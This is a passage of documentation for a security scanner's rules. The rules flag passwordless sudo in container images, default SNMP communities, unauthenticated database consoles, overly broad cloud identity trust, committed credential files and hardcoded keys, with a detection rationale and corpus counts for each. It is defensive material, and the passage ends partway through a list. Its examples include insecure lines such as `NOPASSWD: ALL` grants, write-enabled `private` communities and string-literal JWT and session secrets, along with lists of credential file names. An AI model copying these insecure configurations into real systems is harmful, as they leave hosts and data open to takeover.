The finding names the namespace when the manifest, command, or a nearby `name` shows it. Namespaces for node agents need `privileged`, so the rule skips them by their name, templated or not, or by the file's path: networking such as Flannel, Calico, Cilium, and Multus, load balancers such as MetalLB, storage such as Longhorn, Rook, OpenEBS, CSI drivers, NFS, and Velero, monitoring, logging, and telemetry agents, security agents such as Falco and Tetragon, KubeVirt, GPU and other hardware operators, service meshes, ingress controllers, 5G network functions, and any `*-system` or `*-operator` namespace. It also skips labels whose comment just above gives the reason, such as a DaemonSet's `hostPath` mounts. What is left are application namespaces, so the finding is a warning to move the workloads that need it into a namespace of their own.

These are not reported:

- The `baseline` and `restricted` levels, and `warn` and `audit` labels at any level.
- Namespaces for node agents, as above, and labels with a comment that gives the reason.
- Flux's `name: _` and kpt's `name: example` placeholders, which are read as unnamed.
- The label in other kinds of manifests, such as Kyverno and Gatekeeper policies that require or match it, and in comments.
- Examples, tests, documentation, and local clusters such as kind and minikube.

On 3,203 files from GitHub's code search, in 1,931 repositories, that name the label, the rule reports 582 in 458 repositories: 225 manifests and Helm templates, 150 Terraform files, 149 files of code, such as operators and Pulumi programs, and 58 scripts. Of the 1,577 files outside tests and examples that set `enforce` to `privileged`, the other 995 are mostly namespaces for node agents, which the rule skips. The namespaces it reports include `default`, Argo CD, Traefik, Kafka, CI runners and image builds, media servers, home automation, and blockchain nodes.

## Passwordless Sudo in Images

### `rules.passwordlessSudo.enabled`

The `passwordless-sudo` rule warns, once per file, about container images that give a user or group `sudo` for every command without a password, with `NOPASSWD: ALL`. Images switch to a non-root `USER` so that code running in them, the app or anything that takes it over, cannot act as root. A passwordless `sudo` grant undoes that: one `sudo` command makes that code root in the container, able to read and change everything in it, and to attack the host through the kernel, mounted folders, and the container runtime. The rule reads:

| Form | Example |
| --- | --- |
| Dockerfiles and Containerfiles | `RUN echo "app ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/app`, and `sed` edits of `/etc/sudoers` |
| Sudoers files copied into images | `app ALL=(ALL) NOPASSWD: ALL` in a file named `sudoers` or under `sudoers.d` |
| Image scripts | Entrypoint scripts and scripts under a `docker`, `container`, or `image` folder that write the grant |

The finding names the user or group when the line shows it, such as `the app user`, `the wheel group` for `%wheel`, or `every user` for `ALL ALL=(ALL) NOPASSWD: ALL`. For `sed` edits, only the replacement counts.

These are not reported:

- `NOPASSWD` for single commands, such as `NOPASSWD: /usr/bin/apt-get`, and `sudo` with a password.
- Grants to `root`, which needs none, to the users CI systems run build jobs as, such as `circleci`, `jenkins`, `runner`, and `builder`, and to the users of development, teaching, and VM images, such as `developer`, `vscode`, `learner`, and `vagrant`.
- Development containers, where a developer is the only user and installs tools: `.devcontainer`, Gitpod, `Dockerfile.dev`, and `dev`, `development`, `local`, and `workspace` paths.
- Provisioning scripts for virtual machines outside image folders, such as Vagrant's, and comments, examples, tests, and documentation.

On 1,665 Dockerfiles, Containerfiles, and entrypoint scripts from GitHub's code search, in 1,392 repositories, that write `NOPASSWD`, the rule reports 977 in 879 repositories. The grants go most often to the `sudo` and `wheel` groups, to users such as `user`, `ubuntu`, `appuser`, `nonroot`, `www-data`, `postgres`, and `node`, to a user named by a build argument such as `$USERNAME`, and in 22 files to every user with `ALL ALL=(ALL) NOPASSWD: ALL`. The files not reported grant single commands, give the grant to root, CI build users, or development users, or are development containers, examples, and tests.

## Default SNMP Communities

### `rules.defaultSnmpCommunity.enabled`

The `default-snmp-community` rule flags, once per file, SNMP agents and network devices set up with a default community string, such as `public` or `private`. SNMP v1 and v2c use the community as their only password and send it in clear text, and scanners try the default ones first. A read community gives away a host's or device's interfaces, routes, ARP table, processes, installed software, and often user names; a write community lets anyone change its settings, such as routes, interfaces, and the device's configuration. The rule reads:

| Form | Example |
| --- | --- |
| net-snmp | `rocommunity public` and `rwcommunity private`, with no source or with `default` or `0.0.0.0/0`, and `com2sec NAME default public`, in `snmpd.conf`, templates, and the scripts and Dockerfiles that write it |
| Network devices | `snmp-server community public RO` and `snmp-server community private RW`, in device configs and in playbooks that push them |

The communities it treats as default are `public`, `private`, `community`, `secret`, `admin`, `manager`, `cisco`, `snmp`, `default`, `monitor`, `read`, and `write`. The finding is high when a community allows writes, with `rwcommunity` or `RW`, and a warning for read-only ones.

These are not reported:

- Communities limited to a host or subnet, such as `rocommunity public 10.0.0.0/24` or `com2sec local localhost public`, and read-only device communities behind an access list, such as `snmp-server community public RO 10`.
- Random communities and SNMPv3 users.
- Clients that poll with a community, such as Prometheus's SNMP exporter, Telegraf, and Zabbix templates.
- Lines that look the setting up, such as Ansible's `regexp:` and `grep`, comments, manual pages, exploit and pentest collections, mocks, examples, tests, documentation, and labs.

On 3,342 files from GitHub's code search, in 1,820 repositories, that set `public` or `private` communities, the rule reports 601 in 308 repositories: 303 net-snmp configs, templates, and firmware images, and 298 router and switch configs. 277 are high, because a community allows writes. The files not reported limit the community to a host or subnet, look the line up to replace it, are documentation, manual pages, and exploit collections, or are examples, tests, and labs.

## Database APIs Without a Login

### `rules.databaseApiNoAuth.enabled`

The `database-api-no-auth` rule flags, once per file, database APIs and admin consoles deployed without a login. Each of them puts the database's data, and often its schema, one HTTP request away, so without a login anyone who reaches the port can read, change, and delete it. The rule reads:

| Service | Setting |
| --- | --- |
| Hasura | An `image: hasura/graphql-engine` or a `HASURA_GRAPHQL_DATABASE_URL` setting with no `HASURA_GRAPHQL_ADMIN_SECRET` anywhere in the file, which makes every request the admin |
| PostgREST | `PGRST_DB_ANON_ROLE` or `db-anon-role` set to `postgres`, `supabase_admin`, or another superuser, so anonymous requests run with every privilege |
| mongo-express | `ME_CONFIG_BASICAUTH=false` |
| pgweb | `sosedoff/pgweb` connected to a database with `PGWEB_DATABASE_URL` or `--url`, and no `--auth-user` |
| phpMyAdmin | `AllowNoPassword = true`, which lets accounts without a password in, and `PMA_ARBITRARY=1`, which lets visitors connect it to any server |

The finding is high, except for phpMyAdmin's settings alone, which are a warning, since its login page still stands in front of accounts with passwords.

These are not reported:

- Hasura with an admin secret, PostgREST with a dedicated anonymous role such as `web_anon`, mongo-express with its basic auth, and pgweb with `--auth-user`.
- Hasura's metadata, which names the variable with `from_env`, lists that name the image, and Dockerfiles, whose settings come from the platform at run time.
- phpMyAdmin bundled under `vendor` or `.devilbox`, and `AllowNoPassword` outside PHP configs and Dockerfiles.
- Compose files and bare `.env` files outside a deployment path, as for `default-credentials`, since they are most often a developer's local stack.
- Development setups, comments, examples, tests, and documentation.

On 6,558 files from GitHub's code search, in 4,987 repositories, that configure these services, the rule reports 422 in 399 repositories. 82 are high: 24 Hasura deployments without an admin secret, 24 pgweb deployments without a login, 22 mongo-express deployments with basic auth off, and 12 PostgREST setups that serve anonymous requests as `postgres` or another superuser. The other 340 are warnings for phpMyAdmin configs with `AllowNoPassword`. Most files are not reported because they are a repository's root Compose file, Hasura metadata or example manifests, Dockerfiles that take their settings at run time, or deployments that set the secret or login.

## EKS Roles Any Pod Can Assume

### `rules.eksWildcardTrust.enabled`

The `eks-wildcard-trust` rule flags, once per file, AWS roles trusted through an EKS cluster's OIDC provider, known as IAM roles for service accounts, that any pod can assume. Kubernetes gives each pod a signed token for its service account, and the role's trust policy decides which tokens AWS accepts. When the policy checks only the token's audience, or allows every subject, any pod, including one an attacker deploys or takes over, can trade its token for the role's credentials. The rule reads:

| Form | Example |
| --- | --- |
| Audience only | A trust policy for `sts:AssumeRoleWithWebIdentity` through `oidc.eks.<region>.amazonaws.com` that checks `<provider>:aud` but has no `<provider>:sub` condition |
| Any service account | `"<provider>:sub": "system:serviceaccount:*"` or `system:serviceaccount:*:*` in JSON, Terraform `condition` blocks, CloudFormation, and the CDK's `OpenIdConnectPrincipal` and `FederatedPrincipal` |
| The Terraform module | `namespace_service_accounts = ["*:*"]` in `iam-role-for-service-accounts-eks` |
| A namespace | `system:serviceaccount:payments:*` or `"payments:*"`, as a warning |

These are not reported:

- Trust policies that name the service account, such as `system:serviceaccount:payments:api` or `["kube-system:aws-load-balancer-controller"]`.
- Trust policies for CI providers, which `ci-oidc-trust` reads, and IAM actions with wildcards, such as `s3:*`.
- Comments, examples, tests, and documentation.

On 3,927 files from GitHub's code search, in 2,165 repositories, that write EKS trust policies, the rule reports 121 in 88 repositories: 84 high, for roles any pod in the cluster can assume, and 37 warnings, for roles a whole namespace can. 39 check only the audience. The rest allow `system:serviceaccount:*:*` or a namespace wildcard, in trust JSON, Terraform modules for monitoring, autoscalers, and load balancer controllers, and the CDK. The files not reported name the service account in the subject, as most trust policies do.

## Open Workload Identity Pools

### `rules.gcpWorkloadIdentityTrust.enabled`

The `gcp-workload-identity-trust` rule flags, once per file, Google Cloud Workload Identity pool providers that trust a shared CI service's tokens without limiting them to your own repositories. GitHub Actions, GitLab.com, HCP Terraform, CircleCI, and Buildkite sign tokens for every one of their users with the same issuer, so a provider that only names the issuer accepts a token from anyone's pipeline, and each binding on the pool then hands that pipeline your service account's credentials. The rule reads:

| Form | Example |
| --- | --- |
| A provider with no restrictive condition | `google_iam_workload_identity_pool_provider` with `issuer_uri = "https://token.actions.githubusercontent.com"` and no `attribute_condition`, or a condition that checks only the audience |
| `gcloud` | `gcloud iam workload-identity-pools providers create-oidc --issuer-uri=...` without `--attribute-condition` |
| Config Connector and Pulumi | `IAMWorkloadIdentityPoolProvider` and `WorkloadIdentityPoolProvider` with one of these issuers |
| A pool-wide binding | `principalSet://iam.googleapis.com/projects/<n>/locations/global/workloadIdentityPools/<pool>/*` on a CI pool, named for GitHub, GitLab, or another CI service or set up in the same file, whose provider has no restrictive condition, as a warning |

These are not reported:

- Providers whose condition names your repositories, owner, GitLab project or namespace, HCP Terraform organization or workspace, CircleCI project, or Buildkite organization or pipeline, such as `assertion.repository_owner == 'acme'`, including conditions over several lines, and conditions set from a variable, a module input, or a shell variable, which the file cannot show.
- Pools for other clouds or your own identity provider, and vendored packages and API reference documents.
- Bindings to one repository or attribute, such as `principalSet://.../attribute.repository/acme/deploy`, and self-hosted issuers such as `https://gitlab.acme.io`.
- Comments, examples, tests, and documentation.

Since mid-2023, Google Cloud requires an attribute condition on new GitHub providers, but older providers, other CI services, and the pool-wide bindings remain.

On 2,444 files from GitHub's code search, in 1,776 repositories, that set up Workload Identity Federation, the rule reports 79 in 77 repositories: 77 providers for GitHub Actions, GitLab.com, or HCP Terraform with no attribute condition, most in Terraform and the rest in `gcloud` setup scripts and Pulumi, and 2 pool-wide bindings on a CI pool. Most providers are not reported because they name the repository or owner in the condition, often over several lines or through a variable, and most pool-wide bindings are on pools for other clouds or on CI pools whose provider already limits who gets in.

## Credential Files

### `rules.credentialFiles.enabled`

The `credential-file` rule reports a high-risk finding for files that should not be in a repository. `secret-in-diff` only recognizes a few token formats, so this rule looks at what kind of file it is.

These are reported whenever they are added, changed, or renamed:

| File | Examples |
| --- | --- |
| Private key | `id_rsa`, `id_ed25519`, `*.ppk`, `privkey.pem`, `key.pem`, `server-key.pem` |
| Key file | `*.key`, such as Rails' `config/master.key`. Keynote files share the extension, so a `.key` file only counts when GitHub sends a text patch for it. |
| Key store | `*.p12`, `*.pfx`, `*.jks`, `*.keystore`, `*.bks` |
| Terraform state | `*.tfstate`, `*.tfstate.backup`, which store resource secrets in plain text |
| Credentials file | `.git-credentials`, `.netrc`, `.pgpass`, `.htpasswd`, `.aws/credentials`, `.docker/config.json`, `.kube/config`, `kubeconfig` |
| Cloud service account key | `service-account*.json`, `client_secret*.json` |

Environment and package manager files are often committed on purpose, so they are only reported, with line numbers, when an added line holds a credential:

- In `.env`, `.env.production`, or `prod.env`, a variable whose name ends with a secret word, such as `JWT_SECRET`, `DB_PASSWORD`, `GITHUB_TOKEN`, `STRIPE_SECRET_KEY`, or `SECRET_KEY_BASE`, or any URL with a password in it, such as `postgres://app:hunter2@db/app`. Names that only contain the word, such as `MAX_TOKENS` or `PASSWORD_MIN_LENGTH`, do not count, and neither does `PWD`, the working directory.
- In `.npmrc`, `.yarnrc.yml`, or `.pypirc`, an `_authToken`, `_auth`, `_password`, `npmAuthToken`, or `password` value.

Values are read before redaction. These are not reported: empty values, references such as `${NPM_TOKEN}`, placeholders such as `<your password>` or `changeme`, local development defaults such as `postgres` or `password`, file paths such as `GOOGLE_APPLICATION_CREDENTIALS=./secrets/service-account.json`, URLs pointing at `localhost`, variables with a public prefix (`NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`, `EXPO_PUBLIC_`, `NUXT_PUBLIC_`, `GATSBY_`, `PUBLIC_`), and comment lines.

Example files (`.env.example`, `.env.sample`, `.env.template`, `.env.dist`, `example.env`), public keys (`id_ed25519.pub`, `public-key.pem`), certificates, deleted files, and files under `test/`, `tests/`, `testdata/`, `fixtures/`, `__tests__/`, `__mocks__/`, or `spec/` are not reported. Like `secret-in-diff`, the rule also checks files matched by `ignorePaths`.

## Hardcoded JWT Secrets

### `rules.hardcodedJwtSecret.enabled`

The `hardcoded-jwt-secret` rule reads added lines in source files and reports one warning per file where a JSON Web Token is signed or verified with a key written as text in the call:

| Library | Reported | Safe |
| --- | --- | --- |
| jsonwebtoken (Node.js) | `jwt.sign(payload, "secret")`, `` jwt.verify(token, `secret`) `` | `jwt.sign(payload, process.env.JWT_SECRET)` |
| PyJWT | `jwt.encode(payload, "secret", algorithm="HS256")`, `jwt.decode(token, key="secret")`, `b"secret"` | `jwt.encode(payload, settings.SECRET_KEY)` |
| ruby-jwt | `JWT.encode(payload, "secret", "HS256")` | `JWT.encode(payload, ENV.fetch("JWT_SECRET"))` |
| firebase/php-jwt | `JWT::encode($payload, "secret", "HS256")`, `new Key("secret", "HS256")` | `new Key($_ENV["JWT_SECRET"], "HS256")` |
| java-jwt and jjwt | `Algorithm.HMAC256("secret")`, `.signWith(SignatureAlgorithm.HS256, "secret")`, `Keys.hmacShaKeyFor("secret".getBytes())` | a key read from configuration |
| golang-jwt | `token.SignedString([]byte("secret"))` | `token.SignedString(key)` |
| .NET | `new SymmetricSecurityKey(Encoding.UTF8.GetBytes("secret"))` | a key read from configuration |

Anyone who can read the code, or a copy of it, can sign tokens the application accepts. `secret-in-diff` only recognizes a few token formats, so it misses keys such as `"change-me"`.

- The key must be written in the call itself; a key stored in a variable first is not followed. Template literals and f-strings that insert a value, and public keys or certificates (`-----BEGIN PUBLIC KEY-----`), which only verify tokens, are not reported.
- Comment lines, Python doctest examples (`>>> ...`), documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Hardcoded Session Secrets

### `rules.hardcodedSessionSecret.enabled`

The `hardcoded-session-secret` rule reports, as high risk, one finding per file that sets the key a framework signs session cookies with to text written in the code. Anyone who can read the code, or a copy of it, can make a cookie for any user. Flask, Django, and Rails also sign data they unpickle or unmarshal, so with the key a forged cookie can run code on the server.

| Framework | Settings read |
| --- | --- |
| Express, Koa, Fastify, iron-session | `session({ secret: "..." })`, `cookieSession({ keys: ["..."] })`, `cookieParser("...")`, `app.keys = ["..."]`, `register(fastifyCookie, { secret: "..." })`, and `password` in iron-session's options |
| Flask, Django | `app.secret_key = "..."`, `app.config["SECRET_KEY"] = "..."`, `SECRET_KEY = "..."`, `config.update(SECRET_KEY="...")` |
| Rails, Sinatra, Rack | `config.secret_key_base = "..."`, `secret_key_base:` in `config/secrets.yml`, `set :session_secret, "..."`, `Rack::Session::Cookie, secret: "..."` |
| Phoenix | `secret_key_base: "..."` in `config/*.exs` |
| Go | `sessions.NewCookieStore([]byte("..."))`, gin-contrib's `cookie.NewStore([]byte("..."))`, `securecookie.New([]byte("..."), ...)` |

The keys are found before redaction, which also hides values assigned to `secret_key`, `secret_key_base`, and `session_secret`, so the key never appears in the review.

These are not reported: keys read from the environment or a secret store, including with a fallback, such as `os.environ.get("SECRET_KEY", get_random_secret_key())`; template placeholders, such as Django's `'{{ secret_key }}'` and ERB's `<%= ENV[...] %>`; empty strings; text inside Python docstrings and other strings, such as an error message that mentions `cookieParser("secret")`; comment lines; documentation; test files matched by `rules.missingTests.testGlobs`; fixture directories; and `examples/`, `samples/`, `demos/`, and `docs/`, whose apps commit a key so they run as they are.

On about 99,000 files of library and application code, the rule reports one: the configuration Flask-AppBuilder ships for new apps, which sets `SECRET_KEY` to a fixed string.

## Hardcoded Encryption Keys

### `rules.hardcodedCryptoKey.enabled`

The `hardcoded-crypto-key` rule reports, as high risk, one finding per file that encrypts or signs with a key written in the code. Anyone who can read the code, its history, or the built app, such as a mobile app or a JavaScript bundle, can then decrypt the data and forge what the key protects, such as signed tokens, webhooks, or download links. The key cannot be changed without a release, and every copy of the code shares it.

| Where | Read |
| --- | --- |
| Node.js | The key of `createCipheriv`, `createDecipheriv`, and `createHmac`, WebCrypto's `subtle.importKey('raw', ...)`, and CryptoJS's `AES`, `DES`, `TripleDES`, `Rabbit`, and `RC4` `encrypt` and `decrypt` and `HmacSHA256`, whose text keys are passphrases |
| Python | PyCryptodome's `AES.new`, `DES3.new`, `ChaCha20.new`, and the other ciphers, pyca/cryptography's `Fernet`, `AESGCM`, `ChaCha20Poly1305`, and `algorithms.AES`, and `hmac.new` and `hmac.digest` |
| Java and Kotlin | `new SecretKeySpec(...)` |
| Go | `aes.NewCipher`, `des.NewCipher`, `des.NewTripleDESCipher`, `chacha20poly1305.New`, and the key of `hmac.New` |
| C# | `Key = ...` on a cipher or MAC object, `new HMACSHA256(...)` and the other HMAC classes, and the key of `CreateEncryptor` and `CreateDecryptor` |
| PHP | The key of `openssl_encrypt`, `openssl_decrypt`, `hash_hmac`, and `sodium_crypto_secretbox` |
| Ruby | `cipher.key = ...` and the key of `OpenSSL::HMAC.hexdigest` and `digest` |

A key counts as written in the code when it is text, a byte literal, or bytes made from either, such as `b"..."`, `"...".getBytes()`, `Buffer.from("...")`, `new TextEncoder().encode("...")`, `[]byte("...")`, `Encoding.UTF8.GetBytes("...")`, `bytes.fromhex("...")`, or an array of numbers, or a name assigned one within the 60 lines before. Like the other secret rules, it runs before redaction, which rewrites assignments such as `secretKey = "..."`.

These are not reported: keys from the environment, a configuration object, a key store, or random bytes; template placeholders, such as `{{ key }}`; calls named inside strings, such as an error message; `.Key` on objects that are not ciphers, such as a dictionary entry; comment lines, Python docstrings, documentation, TypeScript declaration files, minified files, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

A key built from other values, such as Tornado's OAuth `b"&".join(parts)`, and filler that an algorithm replaces before use, such as RFC 6979's starting `K = b"\x00" * hlen` in python-ecdsa and oscrypto, are not reported either.

On about 79,200 files of encryption, field encryption, key storage, cryptography, and web libraries and apps, such as crypto-js, aes-js, cryptr, simple-encryptor, mongoose-encryption, prisma-field-encryption, electron-store, @hapi/iron, PyCryptodome, pyca/cryptography, PyNaCl, itsdangerous, django-cryptography, SQLAlchemy-Utils, Lockbox, attr_encrypted, gorilla/securecookie, Ghost, and the apps in the other corpora, the rule reports none: every key there comes from a setting, an argument, or random bytes.

## Public Environment Variables

### `rules.publicEnvSecret.enabled`

The `public-env-secret` rule reports, as high risk, one finding per file that puts a secret in an environment variable the build copies into the JavaScript it sends to browsers. Anyone who opens the site can read these values from the bundle, so a secret in one is public as soon as it is deployed, even if the repository is private.

| Read | Examples |
| --- | --- |
| A public variable named like a secret | `NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`, `EXPO_PUBLIC_`, `NUXT_PUBLIC_`, `NUXT_ENV_`, `GATSBY_`, `VUE_APP_`, and SvelteKit's `PUBLIC_` variables whose names end in `SECRET`, `SECRET_KEY`, `SECRET_ACCESS_KEY`, `PRIVATE_KEY`, `PASSWORD`, `PASSWD`, `DB_PASS`, `SERVICE_ROLE_KEY`, `SERVICE_ACCOUNT_KEY`, `ADMIN_KEY`, `ADMIN_TOKEN`, `DATABASE_URL`, `DB_URL`, `SIGNING_KEY`, `ENCRYPTION_KEY`, or `MASTER_KEY`, in code, `.env` files including examples, CI workflows, and Dockerfiles |
| A variable a bundler setting exposes | A variable named like a secret in Next.js's `env` in `next.config`, Vite's `define`, or webpack's `DefinePlugin` and `EnvironmentPlugin` |

The names are found before redaction, which rewrites lines such as `const secret = process.env.NEXT_PUBLIC_STRIPE_SECRET_KEY`.

API keys and tokens are not reported, since browser SDKs such as Firebase, Mapbox, Stripe's publishable keys, and Supabase's anonymous key are meant to be public. Also not reported: names that only contain a secret word, such as `NEXT_PUBLIC_PASSWORD_MIN_LENGTH`; server-only variables without a public prefix; `env` outside `next.config`, such as Vitest's `test.env`; other Next.js settings, such as `serverRuntimeConfig`; comment lines; documentation; TypeScript declaration files; minified files; lockfiles; test files matched by `rules.missingTests.testGlobs`; and fixture directories. `credential-file` skips public variables, since their values are public by design, so this rule covers them.

On about 117,000 files of library and application code, the rule reports none.

## Token Storage

### `rules.tokenStorage.enabled`

The `token-storage` rule warns, once per file, about auth tokens kept where other code can read them. Any script running on a page can read `localStorage` and `sessionStorage`, so a single cross-site scripting bug, or a compromised third-party script, can send the token to an attacker, who can then use the account until the token expires. On mobile, React Native's AsyncStorage, Android's SharedPreferences, and iOS's UserDefaults are unencrypted files that backups and other tools on the device can read.

| Where | Read |
| --- | --- |
| Browser | `localStorage.setItem(...)` and `sessionStorage.setItem(...)`, and assignments such as `localStorage.token = ...` and `localStorage["id_token"] = ...` |
| React Native | `AsyncStorage.setItem(...)` |
| Android | `putString(...)` and `putStringSet(...)` on SharedPreferences, in files that do not use EncryptedSharedPreferences |
| iOS | `UserDefaults` and `NSUserDefaults` with `forKey:` |

A key counts when its name ends in `token`, `jwt`, or `bearer`, such as `token`, `accessToken`, `refresh_token`, `id_token`, `@auth_token`, or `previewToken`. CSRF and XSRF tokens, push notification, FCM, APNs, and device tokens, and a token's expiry, type, or pagination cursor are not reported.

The lines are found before redaction, which rewrites assignments such as `localStorage.token = token`.

These are not reported: reading tokens back, such as `localStorage.getItem("token")`; secure storage, such as expo-secure-store's `setItemAsync`, the Keychain, and EncryptedSharedPreferences; files whose path names development, local, test, CI, example, sample, or demo code; comment lines, such as the examples in a library's documentation; documentation; TypeScript declaration files; minified files; source maps; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 26,500 source files of authentication libraries, web frameworks, and apps such as Ghost, Strapi, Directus, Supabase's auth client, and Apostrophe, the rule reports one: Nuxt Content's live preview, which keeps its `previewToken` in `sessionStorage`. The `localStorage` calls in Supabase's documentation comments are not reported.

## Secret Logging

### `rules.secretLogging.enabled`

The `secret-logging` rule reads added lines in source files and reports one warning per file where a log or console call writes a value named like a secret:

| Language | Calls read |
| --- | --- |
| JavaScript and TypeScript | `console.log`, `info`, `warn`, `error`, `debug`, `trace`; `logger.*`, `log.*`, `this.logger.*`, `winston.*`, `pino.*`, `bunyan.*` |
| Python | `logging.*`, `logger.*`, `self.logger.*`, `app.logger.*`, `current_app.logger.*` |
| Ruby | `logger.*`, `Rails.logger.*`, with or without parentheses |
| Go | `log.Print*`, `log.Fatal*`, `log.Panic*`, `logger.Info`, `logger.Infof`, and the other levels |
| Java and Kotlin | `log.*`, `logger.*`, `LOG.*`, `LOGGER.*`, `System.out.println`, `System.err.println` |
| C# | `_logger.LogInformation`, `LogDebug`, `LogWarning`, `LogError`, `LogTrace`, `LogCritical`, `Console.WriteLine` |
| PHP | `error_log(...)`, `Log::info(...)` and the other levels |

A value is named like a secret when a word of a name in its arguments is `password`, `passwd`, `passphrase`, `secret`, `token`, `apikey`, `credential`, `credentials`, `authorization`, `privatekey`, or `cvv`, or two words are `api key`, `private key`, `access key`, `client secret`, `card number`, or `session id`, as in `user.password`, `req.headers.authorization`, `process.env.API_TOKEN`, `` `Bearer ${accessToken}` ``, or `f"key={api_key}"`. Names are split on `_` and camelCase, so `tokenizer` and `tokens` do not count.

- Text inside quotes is not a value: `logger.warn("Invalid password")` is not reported, but a value it inserts, such as `${token}`, `{token}` in an f-string, or `#{token}` in Ruby, is.
- Names that describe a secret rather than hold it are not reported, such as `passwordLength`, `tokenType`, `hasToken`, `secretName`, `password.length`, `apiKey.slice(-4)`, or `token.getPrincipal()`.
- The values are found before redaction, which rewrites text such as `f"token={token}"`, and only their line numbers are kept.
- Comment lines, documentation, TypeScript declaration files (`.d.ts`), test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## URL Credentials

### `rules.urlCredentials.enabled`

The `url-credentials` rule reads added lines in every text file and reports one high-risk finding per file with a URL that has a password in it, such as `postgres://app:<password>@db.acme.io/app`, `mongodb+srv://admin:<password>@cluster0.mongodb.net`, `redis://:<password>@cache.acme.io:6379`, `jdbc:mysql://root:<password>@10.0.4.12/orders`, or `https://deploy:<password>@github.com/acme/app.git`. These are often written into code, Docker Compose files, Helm values, or Spring properties.

These are not reported, since they do not hold a real password:

- Template syntax that fills in the password, such as `${DB_PASSWORD}`, `$DB_PASSWORD`, `{{ .Values.password }}`, `{password}`, `<password>`, `%s`, or `%(password)s`.
- Placeholders and local development defaults, such as `password`, `pass`, `secret`, `changeme`, `postgres`, `root`, `guest`, `****`, a password equal to the user name, as in `postgres:postgres`, and documentation pairs such as `scott:tiger`.
- Passwords of one to three characters, as in `u:p@dsn`.
- Hosts such as `localhost`, `127.0.0.1`, `host.docker.internal`, `example.com`, `*.example`, `*.test`, `*.invalid`, `host`, or `hostname`.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories.
- Environment files such as `.env.production`, and package manager files such as `.npmrc`, which `credential-file` reads.

The URLs are found before redaction, and redaction then replaces each reported password, so the review shows `postgres://app:[REDACTED]@db.acme.io/app`. Passwords matched by `security.redaction.allowlist` are neither reported nor redacted. Like `secret-in-diff`, the rule also checks files matched by `ignorePaths`.

## Kubernetes Secrets

### `rules.kubernetesSecretValues.enabled`

The `kubernetes-secret-values` rule reports one high-risk finding per file for Kubernetes Secret manifests committed with credentials in `data` or `stringData`, and for Kustomize `secretGenerator` entries with credentials in `literals`. Secret data is only base64-encoded, not encrypted, so anyone who can read the repository, a fork, or its history can read the values. The finding names the keys and lines, never the values.

A value is reported when it is a credential:
- Its key names a password, token, key, or other credential, such as `password`, `DB_PASSWORD`, `api-token`, `secretkey`, `tls.key`, `htpasswd`, or `.dockerconfigjson`.
- It holds a private key or a URL with a password, whatever its key.
- It is a config file, such as `config.yaml: |`, with a password, secret, token, or key line in it.

`data` values are decoded from base64 before they are checked. The values are read before redaction, which would hide them. Like `secret-in-diff`, the rule also checks files matched by `ignorePaths`.

These are not reported:

- Keys whose values are not secret on their own, such as `username`, `host`, `clientID`, and `tls.crt`.
- Empty values, and values filled in at deploy time, such as `{{ .Values.password }}`, `${DB_PASSWORD}`, or `$(DB_PASSWORD)`.
- Placeholders, plain or base64-encoded, such as `changeme`, `<your-password>`, `REPLACE-WITH-...`, or values with `XXX` in them.
- Secrets encrypted with SOPS, Sealed Secrets, service account token Secrets, other kinds such as ConfigMaps, and generators that read `envs` or `files`.
- Documentation, files whose path names development, local, test, CI, example, sample, or demo manifests, quick starts and playgrounds, end-to-end and integration test setups, `.github`, `hack`, and `docs` folders, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 37,500 YAML files from 103 Kubernetes operators, controllers, and platforms, including 1,261 Secret manifests, the rule reports 15 files:
- 7 are sample Secrets that ship default passwords in deployment folders, from the Percona MongoDB operator, Zalando's Postgres operator, Kubeflow Pipelines, and the Mattermost operator.
- 5 commit TLS private keys, from NGINX Ingress, both Percona operators, Koperator, and Telepresence.
- 2 are config files with credentials, from KubeSphere and the Percona XtraDB operator.
- 1 is Dex's contrib manifest, whose placeholder is base64-encoded twice.

## Deployment Environment Secrets

### `rules.deploymentEnvSecret.enabled`

The `deployment-env-secret` rule reports one high-risk finding per file for passwords, tokens, and keys written in plain text into a deployment's environment. Such a value is committed to the repository, and it shows to anyone who can read the deployment, such as with `kubectl describe` or in the ECS console. The finding names the variables and lines, never the values.

| Format | Read |
| --- | --- |
| Kubernetes and Cloud Run | `env:` entries with `name:` and a literal `value:`, also on one line as `{ name: ..., value: ... }` |
| ECS task definitions and Terraform | `"name"` and `"value"` pairs under `"environment"`, and `name = ...` and `value = ...` under `environment = [` |
| Compose | `environment:` maps and `- NAME=value` lists, in Compose files whose path names production, a stack, a deployment, a release, or Swarm |
| App Engine, Cloud Foundry, and Helm values | `env_variables:`, `env:`, `envVars:`, and `extraEnv:` maps with upper-case variable names |

A variable is a secret when its name ends with a word such as `PASSWORD`, `SECRET`, `TOKEN`, `API_KEY`, `ACCESS_KEY`, `PRIVATE_KEY`, or `CREDENTIALS`, as in `credential-file`. The values are read before redaction, which would hide some of them, and files matched by `ignorePaths` are checked too.

These are not reported:

- Values read from a secret, such as `valueFrom.secretKeyRef`, and references to Secrets Manager, Parameter Store, Secret Manager, Vault, 1Password, or Key Vault.
- Values filled in at deploy time, such as `{{ .Values.db.password }}`, `${SESSION_SECRET}`, or `$(POSTGRES_PASSWORD)`.
- Placeholders and local defaults, such as `changeme`, `<password>`, `postgres`, `root`, `password1`, `s3cr3t`, or `minioadmin`, values with `test`, `example`, `dummy`, or `foo` in them, file and storage paths, switches, numbers, and values shorter than four characters.
- Settings about a secret, such as `DB_PASSWORD_FILE`, `TOKEN_TTL_SECONDS`, or `JWT_SECRET_URL`, public build variables such as `NEXT_PUBLIC_*`, and URLs, which `url-credentials` reads.
- `name` and `value` pairs outside an environment list, and Compose files for a developer's machine, such as `docker-compose.yml`.
- Documentation, CI pipelines, Molecule scenarios, files whose path names development, local, test, CI, example, sample, demo, proof-of-concept, or design files, quick starts and playgrounds, end-to-end and integration test setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 106,600 YAML, Terraform, and HCL files from the Kubernetes, Ansible, Go, and Python projects used for the other rules, the rule reports 9 files:
- 5 are Kong Ingress Controller's Postgres variants, which set `KONG_PG_PASSWORD` and `POSTGRES_PASSWORD` to `kong`.
